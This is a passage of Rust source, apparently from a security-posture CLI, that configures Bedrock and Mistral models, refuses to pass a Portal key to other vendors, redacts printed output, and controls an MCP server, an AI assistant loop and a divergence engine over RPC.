pub(crate) struct BedrockConnection {
    pub region: String,
    /// The region's runtime endpoint, from core (`agentic_list_bedrock_models`).
    pub base_url: String,
    /// An inference profile or model id the key can call.
    pub model: String,
    /// One of the model's reasoning levels, empty for the model's default.
    pub reasoning_effort: String,
}

/// Resolve `--agentic-provider bedrock` from the environment: the key's
/// region (`BEDROCK_REGION_ENVS`), the model (`EDAMAME_LLM_MODEL`, required:
/// which models exist depends on the account and the region) and the
/// reasoning level (`EDAMAME_LLM_REASONING_EFFORT`, else the model's own
/// default). The key and the region are checked against Bedrock by listing
/// the models the key can call, the list the app's model picker shows.
pub(crate) fn resolve_bedrock_connection(
    api_key: &str,
    env: impl Fn(&str) -> Option<String>,
) -> Result<BedrockConnection, String> {
    resolve_bedrock_connection_with(api_key, env, |key, region| {
        edamame_core::api::api_agentic::agentic_list_bedrock_models(key, region)
    })
}

fn resolve_bedrock_connection_with(
    api_key: &str,
    env: impl Fn(&str) -> Option<String>,
    list_models: impl FnOnce(String, String) -> edamame_core::api::api_agentic::BedrockModelsAPI,
) -> Result<BedrockConnection, String> {
    let var = |name: &str| {
        env(name)
            .map(|v| v.trim().to_string())
            .filter(|v| !v.is_empty())
    };
    if api_key.trim().is_empty() {
        return Err(format!(
            "A Bedrock API key is required for provider 'bedrock': set EDAMAME_LLM_API_KEY (or {})",
            BEDROCK_KEY_ENV
        ));
    }
    refuse_portal_key("bedrock", "Bedrock", BEDROCK_KEY_ENV, api_key)?;
    let Some(region) = BEDROCK_REGION_ENVS.iter().find_map(|name| var(name)) else {
        return Err(
            "Provider 'bedrock' needs the AWS region the API key was created in: set EDAMAME_LLM_REGION (for example eu-west-1)"
                .to_string(),
        );
    };
    if var("EDAMAME_LLM_BASE_URL").is_some() {
        warn!(
            "EDAMAME_LLM_BASE_URL is ignored for provider 'bedrock': the endpoint is the region's"
        );
    }

    let listed = list_models(api_key.trim().to_string(), region.clone());
    if !listed.error.is_empty() {
        return Err(format!(
            "Listing the Bedrock models in {} failed: {}",
            region, listed.error
        ));
    }
    let available = || listed_ids(listed.models.iter().map(|m| m.id.as_str()));
    let Some(model) = var("EDAMAME_LLM_MODEL") else {
        return Err(format!(
            "Provider 'bedrock' needs EDAMAME_LLM_MODEL, one of the models this key can call in {}: {}",
            region,
            available()
        ));
    };
    let listed_model = listed.models.iter().find(|m| m.id == model);
    let reasoning_effort = reasoning_level_for(
        &model,
        var("EDAMAME_LLM_REASONING_EFFORT"),
        listed_model.map(|m| (m.reasoning_levels.as_slice(), m.default_reasoning.as_str())),
    )?;
    if listed_model.is_none() {
        // Bedrock lists the models measured with EDAMAME's requests; another
        // one the key can call is the operator's choice.
        warn!(
            "Bedrock model '{}' is not among the models listed for this key in {} ({}); using it as given",
            model,
            region,
            available()
        );
    }
    Ok(BedrockConnection {
        region,
        base_url: listed.base_url,
        model,
        reasoning_effort,
    })
}

/// Mistral's own variable for its API keys (its SDKs read it), read when
/// EDAMAME_LLM_API_KEY is empty.
const MISTRAL_KEY_ENV: &str = "MISTRAL_API_KEY";

/// The Mistral model a daemon connects to, as `background_configure_agentic`
/// saves it. Its endpoint is Mistral's API, whatever base URL is saved.
#[derive(Debug, Clone, PartialEq)]
pub(crate) struct MistralConnection {
    /// The model as the operator named it (an id or an alias the key's list
    /// gives), else the list's default model.
    pub model: String,
    /// One of the model's reasoning levels, empty for the model's default.
    pub reasoning_effort: String,
}

/// Resolve `--agentic-provider mistral` from the environment: the model
/// (`EDAMAME_LLM_MODEL`, else the default model of the key's list) and the
/// reasoning level (`EDAMAME_LLM_REASONING_EFFORT`, else the model's own
/// default). The key is checked against Mistral by listing the models it can
/// call with tools, the list the app's model picker shows.
pub(crate) fn resolve_mistral_connection(
    api_key: &str,
    env: impl Fn(&str) -> Option<String>,
) -> Result<MistralConnection, String> {
    resolve_mistral_connection_with(api_key, env, |key| {
        edamame_core::api::api_agentic::agentic_list_mistral_models(key)
    })
}

fn resolve_mistral_connection_with(
    api_key: &str,
    env: impl Fn(&str) -> Option<String>,
    list_models: impl FnOnce(String) -> edamame_core::api::api_agentic::MistralModelsAPI,
) -> Result<MistralConnection, String> {
    let var = |name: &str| {
        env(name)
            .map(|v| v.trim().to_string())
            .filter(|v| !v.is_empty())
    };
    if api_key.trim().is_empty() {
        return Err(format!(
            "A Mistral API key is required for provider 'mistral': set EDAMAME_LLM_API_KEY (or {})",
            MISTRAL_KEY_ENV
        ));
    }
    refuse_portal_key("mistral", "Mistral", MISTRAL_KEY_ENV, api_key)?;
    if var("EDAMAME_LLM_BASE_URL").is_some() {
        warn!(
            "EDAMAME_LLM_BASE_URL is ignored for provider 'mistral': the key goes to Mistral's API only"
        );
    }

    let listed = list_models(api_key.trim().to_string());
    if !listed.error.is_empty() {
        return Err(format!(
            "Listing the Mistral models failed: {}",
            listed.error
        ));
    }
    let available = || listed_ids(listed.models.iter().map(|m| m.id.as_str()));
    let model = match var("EDAMAME_LLM_MODEL") {
        Some(model) => model,
        None if !listed.default_model.is_empty() => listed.default_model.clone(),
        None => {
            return Err(format!(
                "Provider 'mistral' needs EDAMAME_LLM_MODEL: this key's models do not include the default ({}). It can call: {}",
                edamame_core::agentic::mistral::DEFAULT_MODEL,
                available()
            ));
        }
    };
    // A model answers to its id and to its aliases (`mistral-small-latest`
    // is the newest Mistral Small); the name given is saved as it is.
    let listed_model = listed
        .models
        .iter()
        .find(|m| m.id == model || m.aliases.contains(&model));
    let reasoning_effort = reasoning_level_for(
        &model,
        var("EDAMAME_LLM_REASONING_EFFORT"),
        listed_model.map(|m| (m.reasoning_levels.as_slice(), m.default_reasoning.as_str())),
    )?;
    if listed_model.is_none() {
        // The list leaves out the models Mistral is retiring and those that
        // cannot call tools; another name is the operator's choice, and the
        // connection test after saving says whether the key can call it.
        warn!(
            "Mistral model '{}' is not among the models listed for this key ({}); using it as given",
            model,
            available()
        );
    }
    Ok(MistralConnection {
        model,
        reasoning_effort,
    })
}

/// The prefixes of an EDAMAME Portal API key.
const PORTAL_KEY_PREFIXES: [&str; 2] = ["edm_", "edak_"];

fn is_portal_key(api_key: &str) -> bool {
    let api_key = api_key.trim();
    PORTAL_KEY_PREFIXES
        .iter()
        .any(|prefix| api_key.starts_with(prefix))
}

/// Refuse an EDAMAME Portal key given to a bring-your-own provider, before it
/// is sent anywhere. EDAMAME_LLM_API_KEY is read before the vendor's own
/// variable, so a job that exports a Portal key for another purpose would
/// otherwise hand it to the vendor's API when it lists the models. The key
/// itself is never printed.
fn refuse_portal_key(
    provider: &str,
    vendor: &str,
    vendor_key_env: &str,
    api_key: &str,
) -> Result<(), String> {
    if !is_portal_key(api_key) {
        return Ok(());
    }
    Err(format!(
        "The key given for provider '{}' is an EDAMAME Portal key and is not sent to {}: set EDAMAME_LLM_API_KEY to a {} API key ({} is read only when EDAMAME_LLM_API_KEY is empty), or use --agentic-provider edamame",
        provider, vendor, vendor, vendor_key_env
    ))
}

/// The key `background_configure_agentic` saves: trimmed for a provider whose
/// models were listed with the trimmed key, as given otherwise.
fn saved_api_key(listed: Option<&ListedConnection>, api_key: String) -> String {
    match listed {
        Some(_) => api_key.trim().to_string(),
        None => api_key,
    }
}

/// The ids of a model listing for a message, or why there are none.
fn listed_ids<'a>(ids: impl Iterator<Item = &'a str>) -> String {
    let ids = ids.collect::<Vec<_>>();
    if ids.is_empty() {
        "none listed for this key".to_string()
    } else {
        ids.join(", ")
    }
}

/// The reasoning level to save for `model`: `requested`
/// (`EDAMAME_LLM_REASONING_EFFORT`) when the listed model takes it, else the
/// listed model's default. `listed` is the model's levels and default when the
/// provider's list has it; a model the list does not have gets the requested
/// level as given, and no level is guessed for it.
fn reasoning_level_for(
    model: &str,
    requested: Option<String>,
    listed: Option<(&[String], &str)>,
) -> Result<String, String> {
    match (requested, listed) {
        (Some(level), Some((levels, _))) if !levels.contains(&level) => Err(if levels.is_empty() {
            format!(
                "EDAMAME_LLM_REASONING_EFFORT is '{}' but {} takes no reasoning level",
                level, model
            )
        } else {
            format!(
                "EDAMAME_LLM_REASONING_EFFORT is '{}' but {} takes one of: {}",
                level,
                model,
                levels.join(", ")
            )
        }),
        (Some(level), _) => Ok(level),
        (None, Some((_, default))) => Ok(default.to_string()),
        (None, None) => Ok(String::new()),
    }
}

/// A bring-your-own model whose provider lists the models a key can call
/// (Amazon Bedrock, Mistral AI): checked against that list before it is
/// saved, with a reasoning level of its own, and called once after.
#[derive(Debug, Clone, PartialEq)]
enum ListedConnection {
    Bedrock(BedrockConnection),
    Mistral(MistralConnection),
}

impl ListedConnection {
    fn model(&self) -> &str {
        match self {
            Self::Bedrock(c) => &c.model,
            Self::Mistral(c) => &c.model,
        }
    }

    /// What to save as the base URL: the Bedrock region's endpoint; nothing
    /// for Mistral, whose endpoint is fixed (core does not read it).
    fn base_url(&self) -> &str {
        match self {
            Self::Bedrock(c) => &c.base_url,
            Self::Mistral(_) => "",
        }
    }

    fn reasoning_effort(&self) -> &str {
        match self {
            Self::Bedrock(c) => &c.reasoning_effort,
            Self::Mistral(c) => &c.reasoning_effort,
        }
    }

    /// The provider id, as the log names it.
    fn provider(&self) -> &'static str {
        match self {
            Self::Bedrock(_) => "bedrock",
            Self::Mistral(_) => "mistral",
        }
    }

    /// The vendor, as a refusal names it.
    fn vendor(&self) -> &'static str {
        match self {
            Self::Bedrock(_) => "Bedrock",
            Self::Mistral(_) => "Mistral",
        }
    }

    /// The model and where it is called: a Bedrock key works in its region.
    fn located_model(&self) -> String {
        match self {
            Self::Bedrock(c) => format!("{} in {}", c.model, c.region),
            Self::Mistral(c) => c.model.clone(),
        }
    }
}

/// Once the model is saved: set its reasoning level, then call it once, like
/// the app's Test connection. The listing cannot tell a model the key cannot
/// call, or a refusal of the whole account, from a working model; a pass
/// marks the model tested.
fn finish_listed_connection(connection: &ListedConnection) {
    use edamame_core::api::api_agentic::{agentic_set_llm_reasoning_effort, agentic_test_llm};

    // The level is set on its own and belongs to the model.
    if !agentic_set_llm_reasoning_effort(connection.reasoning_effort().to_string()) {
        error!(
            "Failed to set the reasoning level '{}' of {}",
            connection.reasoning_effort(),
            connection.model()
        );
    }
    let test = agentic_test_llm();
    let (level, message) = connection_test_log(connection, &test.error_code, &test.message);
    if level == tracing::Level::INFO {
        info!("{}", message);
    } else if level == tracing::Level::WARN {
        warn!("{}", message);
    } else {
        error!("{}", message);
    }
}

/// How the connection test of a saved model is logged: configured when it
/// passed, configured with a warning when it did not complete (the network,
/// a timeout, a rate limit), else the provider's refusal with its reason.
fn connection_test_log(
    connection: &ListedConnection,
    error_code: &str,
    message: &str,
) -> (tracing::Level, String) {
    let reasoning = match connection.reasoning_effort() {
        "" => "model default",
        level => level,
    };
    match error_code {
        "none" => (
            tracing::Level::INFO,
            format!(
                "AI Assistant configured: {} / {} (reasoning: {})",
                connection.provider(),
                connection.located_model(),
                reasoning
            ),
        ),
        "network_error" | "timeout" | "rate_limit" => (
            tracing::Level::WARN,
            format!(
                "AI Assistant configured: {} / {} (reasoning: {}), but the connection test did not complete: {}",
                connection.provider(),
                connection.located_model(),
                reasoning,
                message
            ),
        ),
        _ => (
            tracing::Level::ERROR,
            format!(
                "{} refused {}: {}. The AI Assistant cannot call it: set EDAMAME_LLM_MODEL to a model this key can call",
                connection.vendor(),
                connection.located_model(),
                message
            ),
        ),
    }
}

// ============================================================================
// MCP Server Control (for headless/daemon mode)
// ============================================================================

pub fn background_mcp_generate_psk() -> i32 {
    let psk = mcp_generate_psk();
    println!("{}", psk);
    println!("# Save this PSK securely - it's required for MCP client authentication");
    0
}

pub fn background_mcp_start(port: u16, psk: Option<String>, all_interfaces: bool) -> i32 {
    use edamame_core::api::api_agentic::rpc_mcp_start_server;

    // Use provided PSK or generate new one
    let actual_psk = psk.unwrap_or_else(|| {
        let generated = mcp_generate_psk();
        println!("# Generated new PSK: {}", generated);
        println!("# Save this PSK - you'll need it to connect MCP clients");
        generated
    });

    if actual_psk.len() < 32 {
        eprintln!("Error: PSK must be at least 32 characters");
        eprintln!("Generate one with: edamame_posture mcp-generate-psk");
        return ERROR_CODE_PARAM;
    }

    match rpc_mcp_start_server(
        port,
        actual_psk.clone(),
        false,
        all_interfaces,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            if json["success"].as_bool().unwrap_or(false) {
                let bind_addr = if all_interfaces {
                    "<your-ip-address>"
                } else {
                    "127.0.0.1"
                };
                println!("[OK] MCP server started successfully");
                println!("   Port: {}", json["port"]);
                println!("   URL: {}", json["url"].as_str().unwrap_or(""));
                println!("   PSK: {}", actual_psk);
                if all_interfaces {
                    println!("\n[WARN] Warning: Server is listening on ALL network interfaces");
                    println!(
                        "   Accessible from your local network - ensure your network is secure!"
                    );
                }
                println!("\nClaude Desktop config:");
                println!(
                    r#"{{
  "mcpServers": {{
    "edamame": {{
      "command": "npx",
      "args": [
        "mcp-remote",
        "http://{}:{}/mcp",
        "--header",
        "Authorization: Bearer {}"
      ]
    }}
  }}
}}"#,
                    bind_addr, port, actual_psk
                );
                0
            } else {
                eprintln!(
                    "Failed to start MCP server: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error starting MCP server: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_mcp_stop() -> i32 {
    use edamame_core::api::api_agentic::rpc_mcp_stop_server;

    match rpc_mcp_stop_server(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            if json["success"].as_bool().unwrap_or(false) {
                println!("[OK] MCP server stopped");
                0
            } else {
                eprintln!(
                    "Failed to stop MCP server: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error stopping MCP server: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_mcp_status() -> i32 {
    use edamame_core::api::api_agentic::rpc_mcp_get_server_status;

    match rpc_mcp_get_server_status(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            if json["running"].as_bool().unwrap_or(false) {
                println!("[OK] MCP server is running");
                println!("   Port: {}", json["port"]);
                println!("   URL: {}", json["url"].as_str().unwrap_or(""));
            } else {
                println!("MCP server is not running");
            }
            0
        }
        Err(e) => {
            eprintln!("Error querying MCP server status: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agentic_summary() -> i32 {
    let summary = match rpc_agentic_get_summary(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(summary) => summary,
        Err(e) => {
            eprintln!("Error querying agentic summary: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };

    println!("================================================================");
    println!("                    AGENTIC STATUS SUMMARY                      ");
    println!("================================================================");

    // LLM Provider
    println!("\n[LLM Provider]");
    println!("  Provider: {}", summary.provider);
    // For internal provider, model is managed by EDAMAME backend
    let model_display = if summary.model.is_empty() {
        if summary.provider == "internal" {
            "managed by backend"
        } else {
            "default"
        }
    } else {
        &summary.model
    };
    println!("  Model: {}", model_display);
    println!(
        "  API Key: {}",
        if summary.has_api_key {
            "configured"
        } else {
            "not set"
        }
    );
    println!("  Tested: {}", if summary.tested { "yes" } else { "no" });

    // Auto Processing
    println!("\n[Auto Processing]");
    println!(
        "  Enabled: {}",
        if summary.auto_processing_enabled {
            "yes"
        } else {
            "no"
        }
    );
    println!("  Mode: {}", summary.auto_processing_mode);
    println!("  Interval: {}s", summary.auto_processing_interval_secs);
    if let Some(ref last_run) = summary.auto_processing_last_run {
        println!("  Last Run: {}", last_run);
    }
    if let Some(ref next_run) = summary.auto_processing_next_run {
        println!("  Next Run: {}", next_run);
    }

    // Subscription
    println!("\n[Subscription]");
    println!("  Plan: {}", summary.subscription_plan);
    println!("  Usage: {:.1}%", summary.subscription_usage * 100.0);

    // Todos
    println!("\n[Security Findings] Total: {}", summary.todo_counts.total);
    if summary.todo_counts.total > 0 {
        if summary.todo_counts.threats > 0 {
            println!("  Threats: {}", summary.todo_counts.threats);
        }
        if summary.todo_counts.policies > 0 {
            println!("  Policies: {}", summary.todo_counts.policies);
        }
        if summary.todo_counts.network_ports > 0 {
            println!("  Network Ports: {}", summary.todo_counts.network_ports);
        }
        if summary.todo_counts.network_sessions > 0 {
            println!(
                "  Network Sessions: {}",
                summary.todo_counts.network_sessions
            );
        }
        if summary.todo_counts.pwned_breaches > 0 {
            println!("  Pwned Breaches: {}", summary.todo_counts.pwned_breaches);
        }
        if summary.todo_counts.configure > 0 {
            println!("  Configuration: {}", summary.todo_counts.configure);
        }
    }

    // Actions
    println!("\n[Action History] Total: {}", summary.action_counts.total);
    if summary.action_counts.total > 0 {
        if summary.action_counts.pending > 0 {
            println!("  Pending: {}", summary.action_counts.pending);
        }
        if summary.action_counts.executed > 0 {
            println!("  Executed: {}", summary.action_counts.executed);
        }
        if summary.action_counts.escalated > 0 {
            println!("  Escalated: {}", summary.action_counts.escalated);
        }
        if summary.action_counts.failed > 0 {
            println!("  Failed: {}", summary.action_counts.failed);
        }
        if summary.action_counts.undone > 0 {
            println!("  Undone: {}", summary.action_counts.undone);
        }
    }

    // Recent Actions
    if !summary.recent_actions.is_empty() {
        println!("\n[Recent Actions] Last {}:", summary.recent_actions.len());
        for action in &summary.recent_actions {
            let status = if action.success { "OK" } else { "FAIL" };
            println!(
                "  [{}] {} - {} [{}]",
                status, action.action_type, action.result_status, action.timestamp
            );
        }
    }

    // Token Usage
    println!("\n[Token Usage]");
    println!(
        "  Last Hour: {} in / {} out",
        summary.tokens_last_hour_input, summary.tokens_last_hour_output
    );
    println!(
        "  Last 24h: {} in / {} out",
        summary.tokens_last_24h_input, summary.tokens_last_24h_output
    );

    // Slack
    println!("\n[Slack Integration]");
    println!(
        "  Configured: {}",
        if summary.slack_configured {
            "yes"
        } else {
            "no"
        }
    );
    if summary.slack_configured {
        println!("  Actions Channel: {}", summary.slack_actions_channel);
        println!(
            "  Escalations Channel: {}",
            summary.slack_escalations_channel
        );
    }

    // Status
    println!("\n[Status]");
    println!("  Success Count: {}", summary.success_count);
    println!("  Failure Count: {}", summary.failure_count);
    if !summary.last_success_time.is_empty() {
        println!("  Last Success: {}", summary.last_success_time);
    }
    if summary.error_code != "None" {
        println!(
            "  Last Error: {} - {}",
            summary.error_code, summary.error_reason
        );
    }

    println!();
    0
}

/// The Assistant's level as core carries it over RPC: `ConfirmationLevel` as
/// i32 (Auto = 0, Manual = 1, the app's Review), which this CLI calls `auto`
/// and `analyze`. Whether the Assistant runs is `enabled`, not the level.
fn agentic_level_for_mode(mode: &str) -> Option<i32> {
    match mode {
        "auto" => Some(ConfirmationLevel::Auto as i32),
        "analyze" => Some(ConfirmationLevel::Manual as i32),
        _ => None,
    }
}

/// The CLI name of a level read back from `agentic_get_auto_processing_status`.
fn format_agentic_mode(level: i32) -> &'static str {
    if level == ConfirmationLevel::Auto as i32 {
        "auto"
    } else if level == ConfirmationLevel::Manual as i32 {
        "analyze"
    } else {
        "unknown"
    }
}

/// Interval and level to write back when stopping the Assistant: stopping
/// clears `enabled` only, the operator's cadence and level stay.
fn agentic_stop_settings(status: &AgenticAutoProcessingStatusAPI) -> (u64, i32) {
    let interval = if status.interval_secs == 0 {
        3600
    } else {
        status.interval_secs
    };
    (interval, status.mode)
}

pub fn background_agentic_start(mode: &str, interval_secs: u64) -> i32 {
    if interval_secs == 0 {
        eprintln!("Invalid interval: must be >= 1 second");
        return ERROR_CODE_PARAM;
    }

    let Some(confirmation_level) = agentic_level_for_mode(mode) else {
        eprintln!("Invalid mode '{}': expected 'auto' or 'analyze'", mode);
        return ERROR_CODE_PARAM;
    };

    match rpc_agentic_set_auto_processing(
        true,
        interval_secs,
        confirmation_level,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(true) => {
            println!(
                "AI assistant loop started (mode={}, interval={}s).",
                mode, interval_secs
            );
            0
        }
        Ok(false) => {
            eprintln!("Failed to start AI assistant loop");
            ERROR_CODE_SERVER_ERROR
        }
        Err(e) => {
            eprintln!("Error starting AI assistant loop: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agentic_stop() -> i32 {
    let (interval_secs, confirmation_level) = match rpc_agentic_get_auto_processing_status(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(status) => agentic_stop_settings(&status),
        Err(_) => (3600, ConfirmationLevel::Manual as i32),
    };

    match rpc_agentic_set_auto_processing(
        false,
        interval_secs,
        confirmation_level,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(true) => {
            println!("AI assistant loop stopped.");
            0
        }
        Ok(false) => {
            eprintln!("Failed to stop AI assistant loop");
            ERROR_CODE_SERVER_ERROR
        }
        Err(e) => {
            eprintln!("Error stopping AI assistant loop: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agentic_status() -> i32 {
    match rpc_agentic_get_auto_processing_status(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(status) => {
            println!("AI assistant loop:");
            println!("  - Enabled: {}", if status.enabled { "yes" } else { "no" });
            println!("  - Mode: {}", format_agentic_mode(status.mode));
            println!("  - Interval: {}s", status.interval_secs);
            println!(
                "  - Timer registered: {}",
                if status.timer_registered { "yes" } else { "no" }
            );
            if let Some(last_run) = status.last_run {
                println!("  - Last run: {}", last_run);
            }
            if let Some(next_run) = status.next_run {
                println!("  - Next run: {}", next_run);
            }
            0
        }
        Err(e) => {
            eprintln!("Error getting AI assistant loop status: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// An RPC answer as posture prints it: the command lines are redacted, and
/// the descriptions and reasoning that quote them
/// ([`edamame_foundation::redaction::redact_outbound_json`]); nothing a gate
/// reads changes (keys, checks, grades, times, counts).
fn for_print(mut value: serde_json::Value) -> serde_json::Value {
    edamame_foundation::redaction::redact_outbound_json(&mut value);
    value
}

/// An RPC answer posture could not parse, as it prints it in the error:
/// [`for_print`] when it is JSON after all, the redaction of a text that
/// quotes commands otherwise.
fn raw_for_print(raw: &str) -> String {
    edamame_foundation::redaction::redact_outbound_json_text(raw)
}

/// An engine status as posture prints it, without what stays local to the
/// host: the relief counts (`reliefs`, core 2.3.4; `relief_identity`, 2.4.3)
/// and where the credentials of this computer are used
/// (`credential_destinations`, 2.4.3, which names programs and hosts). The
/// operator reads them with `edamame_cli rpc get_detection_relief_log` and
/// `edamame_cli rpc get_attack_pattern_detector_status`; what posture prints
/// reaches CI job logs and artifacts, which are public for public
/// repositories.
fn without_local_counts(mut status: serde_json::Value) -> serde_json::Value {
    if let Some(object) = status.as_object_mut() {
        for local in ["reliefs", "relief_identity", "credential_destinations"] {
            object.remove(local);
        }
    }
    status
}

/// [`print_json_pretty`] for an engine status, without its local counts.
fn print_engine_status_pretty(raw_json: &str, context: &str) -> i32 {
    let json_value: serde_json::Value = match serde_json::from_str(raw_json) {
        Ok(value) => value,
        Err(e) => {
            eprintln!("Error parsing {} JSON: {}", context, e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };
    match serde_json::to_string_pretty(&for_print(without_local_counts(json_value))) {
        Ok(pretty_json) => {
            println!("{}", pretty_json);
            0
        }
        Err(e) => {
            eprintln!("Error formatting {} JSON: {}", context, e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

fn print_json_pretty(raw_json: &str, context: &str) -> i32 {
    let json_value: serde_json::Value = match serde_json::from_str(raw_json) {
        Ok(value) => value,
        Err(e) => {
            eprintln!("Error parsing {} JSON: {}", context, e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };

    match serde_json::to_string_pretty(&for_print(json_value)) {
        Ok(pretty_json) => {
            println!("{}", pretty_json);
            0
        }
        Err(e) => {
            eprintln!("Error formatting {} JSON: {}", context, e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_divergence_upsert_model(window_json: String) -> i32 {
    match rpc_upsert_behavioral_model(
        window_json,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing upsert result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            if json["success"].as_bool().unwrap_or(false) {
                println!("Behavioral model upserted.");
                0
            } else {
                eprintln!(
                    "Failed to upsert behavioral model: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error upserting behavioral model: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_divergence_get_model() -> i32 {
    match rpc_get_behavioral_model(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_json_pretty(&result, "behavioral model"),
        Err(e) => {
            eprintln!("Error getting behavioral model: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_divergence_clear_model() -> i32 {
    match rpc_clear_behavioral_model(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(_) => {
            println!("Behavioral model cleared.");
            0
        }
        Err(e) => {
            eprintln!("Error clearing behavioral model: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Set the divergence engine's adjudication mode on the running daemon (operator plane).
pub fn background_divergence_adjudication_mode(mode: &str) -> i32 {
    match rpc_set_divergence_adjudication_mode(
        mode.to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => match serde_json::from_str::<serde_json::Value>(&result) {
            Ok(json) if json["success"].as_bool().unwrap_or(false) => {
                println!(
                    "Divergence engine adjudication mode set to {}.",
                    json["mode"].as_str().unwrap_or(mode)
                );
                0
            }
            Ok(json) => {
                eprintln!(
                    "Failed to set adjudication mode: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_PARAM
            }
            Err(e) => {
                eprintln!("Error parsing result: {}", e);
                ERROR_CODE_SERVER_ERROR
            }
        },
        Err(e) => {
            eprintln!("Error setting adjudication mode: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_divergence_start(interval_secs: u64) -> i32 {
    match rpc_start_divergence_engine(
        true,
        interval_secs,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing start result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            if json["success"].as_bool().unwrap_or(false) {
                println!("Divergence engine started (interval={}s).", interval_secs);
                0
            } else {
                eprintln!(
                    "Failed to start divergence engine: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error starting divergence engine: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_divergence_stop() -> i32 {
    match rpc_start_divergence_engine(
        false,
        0,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing stop result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };

            if json["success"].as_bool().unwrap_or(false) {
                println!("Divergence engine stopped.");
                0
            } else {
                eprintln!(
                    "Failed to stop divergence engine: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error stopping divergence engine: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_divergence_status() -> i32 {
    match rpc_get_divergence_engine_status(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
